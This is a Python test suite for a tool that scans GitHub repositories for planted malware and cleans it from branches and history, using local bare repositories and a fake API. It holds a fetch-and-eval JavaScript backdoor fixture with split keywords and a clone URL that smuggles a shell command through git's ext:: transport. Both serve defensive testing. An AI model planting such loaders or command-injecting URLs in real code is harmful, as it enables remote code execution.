"""GitHub scan and clean-up against local bare repositories and a fake API. No network, no real account."""

import base64
import json
import os
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from unittest import mock

from gitprotector import github, progress, trust, workers

from . import samples

USER = {"login": "dev", "id": 7}
MANAGE = "import os\nimport utils.session\n\nprint('started')\n"


class LocalClient(github.Client):
    """Repositories are folders instead of https://github.com/ addresses."""

    def __init__(self, web):
        super().__init__("test-token", web=web)

    def git_auth(self):
        return [], dict(os.environ)

    def get(self, path):  # the API's answer for one file version
        name, blob = path.removeprefix("/repos/").split("/git/blobs/")
        data = subprocess.run(["git", "cat-file", "blob", blob], cwd=f"{self.web}{name.split('/')[1]}.git",
                              check=True, capture_output=True).stdout
        return {"encoding": "base64", "size": len(data), "content": base64.encodebytes(data).decode()}


class GitHubClean(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="gp-gh-"))
        env = {"GIT_CONFIG_GLOBAL": str(self.tmp / "gitconfig"), "GIT_CONFIG_NOSYSTEM": "1", "HOME": str(self.tmp),
               "GITPROTECTOR_HOME": str(self.tmp / "home"),
               "GIT_AUTHOR_NAME": "Dev", "GIT_AUTHOR_EMAIL": "dev@example.com",
               "GIT_COMMITTER_NAME": "Dev", "GIT_COMMITTER_EMAIL": "dev@example.com",
               "GIT_AUTHOR_DATE": "2026-12-01T10:00:00+0600", "GIT_COMMITTER_DATE": "2026-12-01T10:00:00+0600"}
        patcher = mock.patch.dict(os.environ, env)
        patcher.start()
        self.addCleanup(patcher.stop)
        (self.tmp / "gitconfig").write_text("[init]\n\tdefaultBranch = main\n[core]\n\tautocrlf = false\n")
        self.client = LocalClient(self.tmp.as_posix() + "/")
        self.work = self.tmp / "work"
        self.repo = self.new_repo("app")

    def tearDown(self):
        github._remove_tree(self.tmp)

    def git(self, *args, cwd=None):
        p = subprocess.run(["git", *args], cwd=cwd or self.work, capture_output=True, text=True, encoding="utf-8")
        self.assertEqual(0, p.returncode, p.stderr)
        return p.stdout.strip()

    def new_repo(self, name):
        remote = self.tmp / f"{name}.git"
        self.git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        return {"full_name": f"dev/{name}", "clone_url": remote.as_posix(), "permissions": {"push": True}}

    def commit(self, message, files):
        if not self.work.exists():
            self.git("init", "-q", str(self.work), cwd=self.tmp)
        for rel, text in files.items():
            p = self.work / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text, encoding="utf-8", newline="\n")
        self.git("add", "-A")
        self.git("commit", "-q", "-m", message)
        self.git("push", "-q", self.repo["clone_url"], "HEAD:refs/heads/main")
        return self.git("rev-parse", "HEAD")

    def infect(self):
        self.first = self.commit("first", {"app.py": samples.CLEAN_PY, "manage.py": "print('started')\n"})
        self.commit("attack", {".vscode/ino": samples.INO, ".vscode/tasks.json": samples.VSCODE_TASKS,
                               "utils/session.py": samples.SESSION_PY, "manage.py": MANAGE})
        return self.commit("real work", {"feature.py": "x = 1\n"})

    def scan(self):
        res = github.scan_all(self.client, [self.repo])
        self.assertEqual([], res.errors)
        return res.hits

    def show(self, spec):
        return self.git("show", spec, cwd=self.repo["clone_url"])

    def tip(self):
        return self.git("rev-parse", "main", cwd=self.repo["clone_url"])

    def files(self):
        return set(self.git("ls-tree", "-r", "--name-only", "main", cwd=self.repo["clone_url"]).split())

    def clean(self, **kw):
        jobs = github.plan(self.scan(), history=kw.get("history", False))
        (sha, paths), = jobs.values()
        return github.clean_branch(self.client, self.repo, "main", sha, USER, paths, **kw)

    def test_commit_mode_removes_malware_and_keeps_work(self):
        old = self.infect()
        res = self.clean()
        self.assertEqual([], res.errors)
        self.assertEqual({"app.py", "manage.py", "feature.py"}, self.files())
        self.assertIn("[Git Protector]", self.show("main:manage.py"))
        self.assertEqual(old, self.git("rev-parse", "main^", cwd=self.repo["clone_url"]), "nothing rewritten")
        self.assertTrue(all(h.in_history for h in self.scan()))

    def test_history_mode_removes_every_trace_and_keeps_commits(self):
        old = self.infect()
        before = self.show("main --format=%s|%an|%aI|%cI -s".split()[0]).splitlines()[0]
        self.assertTrue(before)
        fmt = ["log", "--format=%s|%an|%ae|%aI|%cI", "main"]
        log = self.git(*fmt, cwd=self.repo["clone_url"])
        res = self.clean(history=True)
        self.assertEqual([], res.errors)
        self.assertEqual(log, self.git(*fmt, cwd=self.repo["clone_url"]))
        self.assertEqual(self.first, self.git("rev-parse", "main~2", cwd=self.repo["clone_url"]), "clean part untouched")
        self.assertEqual([], self.scan())
        self.assertIn("feature.py", self.files())
        # the backup holds the original branch
        bundle, = (self.tmp / "home" / "github-backups").glob("*.bundle")
        self.assertIn(old, self.git("bundle", "list-heads", str(bundle), cwd=self.tmp))

    def test_history_mode_after_commit_mode(self):
        self.infect()
        self.clean()
        self.assertEqual({}, github.plan(self.scan()))
        self.assertEqual([], self.clean(history=True).errors)
        self.assertEqual([], self.scan())

    def test_merge_commits_survive(self):
        self.infect()
        self.git("checkout", "-q", "-b", "side", self.first)
        (self.work / "side.py").write_text("y = 2\n")
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "side")
        self.git("checkout", "-q", "-")
        self.git("merge", "-q", "--no-ff", "-m", "merge", "side")
        self.git("push", "-q", self.repo["clone_url"], "HEAD:refs/heads/main")
        self.assertEqual([], self.clean(history=True).errors)
        self.assertEqual(3, len(self.git("rev-list", "--parents", "-n1", "main", cwd=self.repo["clone_url"]).split()))
        self.assertIn("side.py", self.files())
        self.assertEqual([], self.scan())

    def test_infected_vscode_folder_goes_completely(self):
        for history in (False, True):
            self.commit(f"x{history}", {".vscode/ino": samples.INO, ".vscode/launch.json": "{}\n", "a.py": "x = 1\n",
                                        "clean/.vscode/launch.json": "{}\n"})
            self.assertEqual([], self.clean(history=history).errors)
            self.assertEqual({"a.py", "clean/.vscode/launch.json"}, self.files())
            shutil.rmtree(self.work, onerror=lambda f, p, _: (os.chmod(p, 0o700), f(p)))
            self.repo = self.new_repo("second")

    def test_init_variant_keeps_package_json(self):
        self.commit("x", {"web/package.json": samples.PKG_SIDE_FILE, "web/init": samples.INIT_JS})
        self.assertEqual([], self.clean().errors)
        self.assertEqual({"web/package.json"}, self.files())
        self.assertEqual("next dev -p 21000", json.loads(self.show("main:web/package.json"))["scripts"]["dev"])

    def test_heuristics_and_packages_are_not_touched_without_a_choice(self):
        self.commit("x", {"lib.js": samples.INO, "node_modules/a/.vscode/ino": samples.INO, ".env": "A=1\n"})
        hits = self.scan()
        self.assertTrue({"lib.js", ".env"} <= {h.finding.path for h in hits})
        self.assertEqual({}, github.plan(hits))
        chosen = [h for h in hits if h.finding.path in ("lib.js", "node_modules/a/.vscode/ino")]
        (sha, paths), = github.plan(hits, chosen).values()
        self.assertEqual({"lib.js"}, paths)
        res = github.clean_branch(self.client, self.repo, "main", sha, USER, paths)
        self.assertEqual([], res.errors)
        self.assertEqual({".env", "node_modules/a/.vscode/ino"}, self.files())

    def test_changed_branch_archived_and_readonly_are_refused(self):
        old = self.infect()
        new = self.commit("more", {"b.py": "z = 3\n"})
        cases = [(self.repo, old, "changed since"), ({**self.repo, "archived": True}, new, "archived"),
                 ({**self.repo, "permissions": {"push": False}}, new, "no write access")]
        for repo, sha, why in cases:
            res = github.clean_branch(self.client, repo, "main", sha, USER, history=True)
            self.assertIn(why, res.errors[0])
        self.assertEqual(new, self.tip())

    def test_push_race_is_refused(self):
        """Someone pushes between our fetch and our push: their commit must survive."""
        self.infect()
        real, raced = github.RepoClone.push, []

        def push(clone, *args, **kw):
            raced.append(self.commit("race", {"race.py": "r = 1\n"}))
            return real(clone, *args, **kw)
        for history in (True, False):
            with mock.patch.object(github.RepoClone, "push", push):
                self.assertTrue(self.clean(history=history).errors)
            self.assertEqual(raced[-1], self.tip())
            (self.work / "race.py").unlink()

    def test_dry_run_changes_nothing_and_one_bad_repo_does_not_stop_the_rest(self):
        old = self.infect()
        self.assertTrue(self.clean(dry_run=True).done)
        self.assertEqual(old, self.tip())
        gone = {"full_name": "dev/gone", "clone_url": self.client.web + "gone.git"}
        evil = {"full_name": "dev/evil", "clone_url": "ext::sh -c evil"}
        empty = self.new_repo("empty")
        res = github.scan_all(self.client, [gone, evil, empty, self.repo])
        self.assertEqual(2, len(res.errors))
        self.assertEqual(2, res.repos)
        self.assertTrue(res.hits)
        self.assertEqual([], list((self.tmp / "home" / "github-work").iterdir()), "temporary clones are removed")


    # ------------------------------------------------ false alarms

    BACKDOOR = ("export default async () => {\n  const r = await fet" "ch(at" "ob(process.env.KEY));\n"
                "  ev" "al(await r.text());\n};\n")

    def mark(self, hits, hit):
        chosen = [h for h in hits if (h.finding.path, h.blob) == (hit.finding.path, hit.blob)]
        data = github.flagged_file(self.client, chosen)
        rules = sorted({h.finding.rule for h in chosen})
        self.assertEqual(rules, trust.mark(hit.finding.path, data, rules))
        return github.apply_marks(hits, hit, data)

    def test_marked_file_is_still_listed_but_never_cleaned(self):
        old = self.commit("x", {"web/vite.config.ts": self.BACKDOOR})
        self.git("push", "-q", self.repo["clone_url"], "HEAD:refs/heads/dev")
        hits = self.scan()
        self.assertEqual({"main", "dev"}, {b for _, b in github.plan(hits)})
        now = self.mark(hits, hits[0])
        self.assertEqual(len(hits), len(now))
        for listed in (now, self.scan()):  # at once, on both branches, and after a new scan
            self.assertEqual({"main", "dev"}, {h.branch for h in listed})
            self.assertEqual({(True, "info")}, {(h.finding.trusted, h.finding.severity) for h in listed})
            self.assertEqual({}, github.plan(listed))
            self.assertEqual({}, github.plan(listed, listed, history=True))
        self.assertEqual(old, self.tip())
        self.commit("changed", {"web/vite.config.ts": self.BACKDOOR + "// more\n"})
        self.assertEqual({("dev/app", "main")}, set(github.plan(self.scan())))

    def test_mark_does_not_hide_another_version_in_old_commits(self):
        self.commit("old", {"vite.config.ts": self.BACKDOOR + "// other\n"})
        self.commit("new", {"vite.config.ts": self.BACKDOOR})
        hits = self.scan()
        self.assertFalse(any(h.in_history for h in hits))
        self.mark(hits, hits[0])
        self.assertEqual([False], [h.finding.trusted for h in self.scan() if h.in_history])

    def test_only_the_scanned_content_can_be_marked(self):
        self.commit("x", {"vite.config.ts": self.BACKDOOR})
        hit = self.scan()[0]
        for answer in ({"encoding": "base64", "content": base64.b64encode(b"other").decode()}, {"encoding": "none"}, []):
            with mock.patch.object(self.client, "get", lambda _path: answer), self.assertRaises(github.GitHubError):
                github.flagged_file(self.client, [hit])

    # ------------------------------------------------ several repositories at once

    def copies(self, n):
        """n repositories with the same (infected) content."""
        out = []
        for i in range(n):
            repo = self.new_repo(f"copy{i}")
            self.git("push", "-q", repo["clone_url"], "HEAD:refs/heads/main")
            out.append(repo)
        return out

    def test_repositories_are_scanned_together_and_reported_in_order(self):
        self.infect()
        repos = self.copies(5)
        gone = {"full_name": "dev/gone", "clone_url": self.client.web + "gone.git"}
        meet, real = threading.Barrier(5, timeout=20), github.RepoClone.__enter__

        def enter(clone):
            if clone.name != "dev/gone":
                meet.wait()  # passes only if five are open at the same time
                time.sleep(.05 * (5 - int(clone.name[-1])))  # the first one finishes last
            return real(clone)
        job = progress.Tracker("x", github.SCAN_STEPS)
        with mock.patch.object(github.RepoClone, "__enter__", enter):
            res = github.scan_all(self.client, [repos[0], gone, *repos[1:]], progress=job)
        self.assertEqual((5, 1, False), (res.repos, len(res.errors), res.cancelled))
        self.assertEqual([r["full_name"] for r in repos], list(dict.fromkeys(h.repo for h in res.hits)))
        self.assertEqual((6, 6, len(res.hits)), (job.parts_done, job.part_total, job.findings))
        one = github.scan_all(self.client, repos[:1])
        self.assertEqual([h.finding for h in one.hits], [h.finding for h in res.hits if h.repo == repos[0]["full_name"]])

    def test_dropped_download_is_tried_again(self):
        for message, tries, ok in (("error: RPC failed; curl 18\nfatal: early EOF", 2, True),
                                   ("error: RPC failed; curl 56\nfatal: early EOF", 3, False),
                                   ("remote: Repository not found.\nfatal: repository 'x' not found", 1, False)):
            calls = []

            def fake(args, *_):
                calls.append(args)
                if not ok or len(calls) < 2:
                    raise github.gitutil.GitError(f"git clone failed: {message}")
            repo = {"full_name": "me/x", "clone_url": "https://github.com/me/x.git"}
            with mock.patch.object(github, "_run_stoppable", fake), mock.patch.object(github, "RETRY_WAITS", (0, 0)):
                clone = github.RepoClone(github.Client("a" * 40), repo)
                if ok:
                    with clone:
                        pass
                else:
                    with self.assertRaisesRegex(github.GitHubError, "Not scanned"):
                        clone.__enter__()
            self.assertEqual(len(calls), tries)

    def test_stop_ends_a_running_download(self):
        slow = [sys.executable, "-c", "import time; time.sleep(60)"]
        real, cancel, started = subprocess.Popen, threading.Event(), []

        def popen(args, **kw):
            if "clone" in args:
                started.append(1)
                threading.Timer(.5, cancel.set).start()
                args = slow
            return real(args, **kw)
        begin = time.time()
        with mock.patch.object(github.subprocess, "Popen", popen):
            res = github.scan_all(self.client, [self.repo] * 20, cancel=cancel)
        self.assertTrue(res.cancelled)
        self.assertEqual((0, []), (res.repos, res.errors))
        self.assertLess(time.time() - begin, 15)
        self.assertLessEqual(len(started), github.SCANS_AT_ONCE)
        self.assertEqual([], list((self.tmp / "home" / "github-work").iterdir()))

    def test_workers_find_the_same(self):
        self.infect()
        self.commit("many", {f"src/f{i}.js": f"export const a{i} = {i};\n" for i in range(450)})
        alone = self.scan()
        with mock.patch.object(workers, "MIN_FILES", 400), \
                mock.patch.object(workers.Pool, "submit", autospec=True, side_effect=workers.Pool.submit) as submit:
            shared = self.scan()
        self.assertGreater(submit.call_count, 1)
        self.assertEqual(alone, shared)

    def test_clean_all(self):
        self.infect()
        a, b, c = self.copies(3)
        self.git("push", "-q", a["clone_url"], "HEAD:refs/heads/dev")
        hits = github.scan_all(self.client, [a, b, c]).hits
        jobs = github.plan(hits, history=True)
        by_name = {r["full_name"]: r for r in (a, {**b, "archived": True}, c)}
        real, active, most = github.clean_branch, [], []

        def watched(client, repo, *args):
            self.assertNotIn(repo["full_name"], active, "branches of one repository must wait for each other")
            active.append(repo["full_name"])
            most.append(len(active))
            time.sleep(.2)
            try:
                return real(client, repo, *args)
            finally:
                active.remove(repo["full_name"])
        with mock.patch.object(github, "clean_branch", watched):
            out = github.clean_all(self.client, by_name, jobs, USER, history=True)
        self.assertEqual(list(jobs), [key for key, _ in out])
        self.assertEqual(3, max(most))
        for (repo, _), res in out:
            self.assertEqual(repo == b["full_name"], bool(res.errors), res.errors)
        self.assertEqual({b["full_name"]}, {h.repo for h in github.scan_all(self.client, [a, b, c]).hits})
        self.assertEqual(3, len(list((self.tmp / "home" / "github-backups").glob("*.bundle"))))

    def test_clean_all_stopped(self):
        old = self.infect()
        cancel = threading.Event()
        cancel.set()
        jobs = github.plan(self.scan())
        (_, res), = github.clean_all(self.client, {self.repo["full_name"]: self.repo}, jobs, USER, cancel=cancel)
        self.assertIn("not changed", res.warnings[0])
        self.assertEqual(([], old), (res.done, self.tip()))


class GitHubLogin(unittest.TestCase):
    def fill(self, host):
        opts, env = github.Client("secret-token").git_auth()
        self.assertNotIn("secret-token", " ".join(opts))
        env.update(GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1", GIT_ASKPASS="", SSH_ASKPASS="")
        return subprocess.run(["git", *opts, "credential", "fill"], input=f"protocol=https\nhost={host}\n\n", env=env,
                              capture_output=True, text=True).stdout

    def test_token_only_goes_to_github(self):
        self.assertIn("password=secret-token", self.fill("github.com"))
        for host in ("example.com", "github.com.example.com"):
            self.assertNotIn("secret-token", self.fill(host))

    def test_api_pages_errors_and_redirects(self):
        seen = []

        class Handler(BaseHTTPRequestHandler):
            def do_GET(self):
                seen.append((self.path, self.headers.get("Authorization")))
                if self.path == "/user":
                    self.send_response(302)
                    self.send_header("Location", "/stolen")
                    self.end_headers()
                    return
                n = 100 if "&page=1&" in self.path else 3
                body = json.dumps([{"full_name": "x"}] * n).encode()
                self.send_response(200)
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass
        srv = HTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            client = github.Client("tok", api=f"http://127.0.0.1:{srv.server_port}")
            self.assertEqual(103, len(client.repos()))
            with self.assertRaises(github.GitHubError):
                client.user()
        finally:
            srv.shutdown()
            srv.server_close()
        self.assertEqual("Bearer tok", seen[0][1])
        self.assertNotIn("/stolen", [p for p, _ in seen])

    def test_bad_tokens_are_refused(self):
        for token in ("", "  ", "a\nb"):
            with self.assertRaises(github.GitHubError):
                github.Client(token)


if __name__ == "__main__":
    unittest.main()
